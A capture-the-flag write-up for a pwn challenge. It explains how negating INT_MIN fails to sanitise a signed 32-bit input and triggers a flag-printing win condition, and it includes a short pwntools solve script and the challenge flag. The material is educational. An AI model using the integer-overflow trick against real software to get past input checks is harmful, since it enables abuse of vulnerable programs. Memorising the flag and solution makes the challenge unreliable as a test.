# Coming Together · Pwn · 100 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{tw0s_c0mpl3men+_M3}`

## Challenge

> You have yours and I have mine. Together we have something larger than ourselves.

Remote: `nc oq7qaruz5vsw.boroctf.com 25287`

Handout: `chal` (15.8 KB, x86-64 Linux ELF)

## Recon

The binary is a small interactive program. Static analysis / reading the solve script comments reveals the logic:

1. The program has a hard-coded value `my = 2`.
2. It asks the user to contribute a number, reads it with `atoi` into a **signed 32-bit integer** `your_number`.
3. Two sanitisation checks are applied:
   - if `your_number > 10000` → clamp to 1
   - if `your_number < 0` → negate it: `your_number = -your_number`
4. It computes `total = my + your_number` (i.e. `2 + your_number`).
5. If `total < 0` → it reads and prints `flag.txt`.

The challenge title and flavour text hint at two's complement integer arithmetic — "together we have something larger than ourselves" refers to signed overflow.

## Vulnerability / key insight

The bug is a **signed 32-bit integer overflow** triggered via two's complement edge-case exploitation.

**The key number: `INT_MIN = -2147483648` ($-2^{31}$).**

In C's signed 32-bit arithmetic, `INT_MIN` is special because its negation **overflows** — there is no positive counterpart:

$$-(-2^{31}) = 2^{31}$$

but $2^{31}$ does not fit in a signed 32-bit integer (max is $2^{31} - 1$), so the result **wraps back to** $-2^{31}$ (undefined behaviour in C, but on x86-64 with standard GCC/clang the NEG instruction produces this result reliably).

So the sanitisation branch `if (your_number < 0) { your_number = -your_number; }` **does nothing** when `your_number == INT_MIN` — the value stays $-2147483648$.

Then:

$$\text{total} = 2 + (-2147483648) = -2147483646$$

which is negative, so the win condition triggers.

**General lesson:** any signed-integer check that negates a negative value is vulnerable to the `INT_MIN` trick. The negation guard does not cover the minimum representable value. This is a classic two's complement pitfall (hence the flag: `tw0s_c0mpl3men+_M3`).

## Exploitation

Send `INT_MIN` (`-2147483648`) as the contributed number:

1. The value is `< 0`, so the program negates it — but negation of `INT_MIN` overflows back to `INT_MIN`.
2. `total = 2 + (-2147483648) = -2147483646 < 0` → win condition.
3. The binary reads and prints `flag.txt`.

### solve.py

```python
#!/usr/bin/env python3
from pwn import *
import sys

context.log_level = 'info'

if len(sys.argv) > 1 and sys.argv[1] == 'remote':
    io = remote('oq7qaruz5vsw.boroctf.com', 25287)
else:
    io = process('/work/handout/chal')

# Logic: my=2; read your_number (atoi). if >10000 ->1; if <0 -> negate.
# total = 2 + your_number; if total < 0 -> reads flag.txt.
# INT_MIN = -2147483648: not >10000, is <0 -> neg(INT_MIN)=INT_MIN (still neg).
# total = 2 + (-2147483648) overflows negative -> win.
io.sendlineafter(b'contribute?', b'-2147483648')
io.recvall(timeout=5)
data = io.clean(timeout=2)
print(io.buffer)
```

Run against remote:

```
python3 solve.py remote
```

## Flag & lesson

```
boroCTF{tw0s_c0mpl3men+_M3}
```

When a program negates a signed integer to guard against negative values, it is still bypassed by `INT_MIN` ($-2^{31}$) because $-(-2^{31})$ overflows back to $-2^{31}$ in 32-bit signed arithmetic. Always check for this edge case in sanitisation routines — and in CTF, the name/flavour text often telegraphs the exact technique ("two's complement").
